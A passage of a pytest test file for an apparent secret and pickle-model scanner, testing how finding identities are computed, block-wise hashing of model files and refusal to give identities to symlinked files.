        f.severity = Severity.MEDIUM
    marks, extras, _gone = _mark(h, b)
    hf = _active_for(h, "aws-access-key-id")[0]
    assert _status_of(h, marks, hf) == "new"
    assert extras[h.result["active"].index(hf)] is None


def test_identities_are_taken_before_the_merge(tmp_path, monkeypatch):
    """Guard: every identity is taken before interpret merges the findings."""
    _write(str(tmp_path), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    order = []
    real_ident = interpret.finding_identity
    real_interp = interpret.interpret

    def ident(*args, **kwargs):
        order.append("identity")
        return real_ident(*args, **kwargs)

    def interp(*args, **kwargs):
        order.append("interpret")
        return real_interp(*args, **kwargs)

    monkeypatch.setattr(interpret, "finding_identity", ident)
    monkeypatch.setattr(interpret, "interpret", interp)
    scan = _scan(str(tmp_path), identities=True)
    assert scan.raw_findings
    assert "identity" in order
    assert "interpret" in order
    assert order.index("interpret") == order.count("identity")
    assert order[-1] == "interpret"
    assert all(step == "identity" for step in order[:-1])


def test_model_file_is_hashed_in_blocks(tmp_path, monkeypatch):
    """Guard: a model file is hashed in blocks of at most 1 MB, once, and a changed byte is new."""
    size = 3 * 1024 * 1024
    base = tmp_path / "base"
    head = tmp_path / "head"
    os.makedirs(base)
    os.makedirs(head)
    body = b"a" * size
    (base / "weights.bin").write_bytes(body)
    (head / "weights.bin").write_bytes(body)
    sizes = []
    opens = []
    real_open = core.open_regular

    class _RecordReads:
        def __init__(self, inner):
            self._inner = inner

        def read(self, n=-1):
            sizes.append(n)
            return self._inner.read(n)

        def close(self):
            return self._inner.close()

        def __enter__(self):
            self._inner.__enter__()
            return self

        def __exit__(self, *exc):
            return self._inner.__exit__(*exc)

    def wrapped(path):
        opens.append(path)
        return _RecordReads(real_open(path))

    monkeypatch.setattr(core, "open_regular", wrapped)
    first = _finding(engine="model", rule_id="model-pickle-critical",
                     file="weights.bin", line=10, end_line=0,
                     snippet="GLOBAL one.two")
    second = _finding(engine="model", rule_id="model-pickle-high",
                      file="weights.bin", line=20, end_line=0,
                      snippet="GLOBAL three.four")
    cache = {}
    interpret.finding_identity(first, str(head), _read_raw, cache)
    interpret.finding_identity(second, str(head), _read_raw, cache)
    assert opens
    assert len(opens) == 1
    assert sizes
    assert all(n is not None and 0 <= n <= 1024 * 1024 for n in sizes)

    changed = bytearray(body)
    changed[-1] = ord("b")
    (head / "weights.bin").write_bytes(bytes(changed))
    ih = interpret.finding_identity(first, str(head), _read_raw)
    ib = interpret.finding_identity(first, str(base), _read_raw)
    assert ih[3] == "file" and ib[3] == "file"
    marks, _extras, _gone = interpret.mark_new(
        _hand_side([first], [ih]), [_hand_side([first], [ib])])
    assert marks == ["new"]


def test_link_in_place_of_the_file_has_no_identity(tmp_path):
    """Guard: a link in place of the file, even to an equal file, has identity None."""
    root = tmp_path / "tree"
    other = tmp_path / "other"
    os.makedirs(root)
    os.makedirs(other)
    target = _write(str(other), "keys.py", 'KEY = "' + _AWS_A + '"\n')
    link = os.path.join(str(root), "keys.py")
    os.symlink(target, link)
    secret = _finding(file="keys.py")
    model = _finding(engine="model", rule_id="model-pickle-critical",
                     file="keys.py", line=1, end_line=0, snippet="GLOBAL one.two")

    def follow(path):
        try:
            with open(path, "rb") as fh:
                return fh.read()
        except OSError:
            return None

    # A reader that follows the link must not hide it: identity still refuses.
    assert interpret.finding_identity(secret, str(root), follow) is None
    assert interpret.finding_identity(model, str(root), follow) is None

